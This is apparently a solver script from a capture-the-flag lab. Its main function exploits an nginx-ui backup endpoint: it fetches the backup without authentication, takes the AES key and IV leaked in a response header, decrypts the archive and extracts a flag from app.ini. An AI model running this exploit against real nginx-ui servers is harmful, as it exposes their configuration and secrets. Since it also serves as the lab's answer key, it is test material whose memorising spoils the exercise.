import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import base64
import io
import json
import re
import select
import socket
import struct
import time
import urllib.parse
import uuid
import zipfile


def solve_nginx_ui():
    s = connect_chain(8, "l8-nginx-ui", 9000)
    s.sendall(b"GET /api/backup HTTP/1.1\r\nHost: l8-nginx-ui:9000\r\n"
              b"Connection: close\r\n\r\n")
    raw = b""
    s.settimeout(5)
    try:
        while True:
            d = s.recv(65536)
            if not d:
                break
            raw += d
    except OSError:
        pass
    s.close()
    head, _, body = raw.partition(b"\r\n\r\n")
    hdrs = {}
    for line in head.decode("latin1").split("\r\n")[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            hdrs[k.strip().lower()] = v.strip()
    sec = hdrs.get("x-backup-security", "")
    key_b, iv_b = sec.split(":", 1)
    key = base64.b64decode(key_b)
    iv = base64.b64decode(iv_b)
    outer = zipfile.ZipFile(io.BytesIO(body))
    enc = outer.read("nginx-ui.zip")
    dec = aes_cbc_decrypt(enc, key, iv)
    inner = zipfile.ZipFile(io.BytesIO(dec))
    for name in inner.namelist():
        if name.endswith("app.ini"):
            return find_flag(inner.read(name).decode("utf-8", "replace"))
    return None


def solve(meta):
    for m in sorted([x for x in meta if x["zone"] == 8 and not x["hidden"]
                     and x["kind"] not in BRANCH_KINDS],
                    key=lambda x: int(x["id"][4:])):
        solve_standard(8, m["svc"], m["id"], m["kind"], m["path"],
                       service_call(8, m["svc"]))
    if not C.TOKENS.get(9):
        C.reveal_for(8, *C.REVEAL_OF[8])
    f = solve_nginx_ui()
    if f:
        C.RESULTS["flag71"] = f
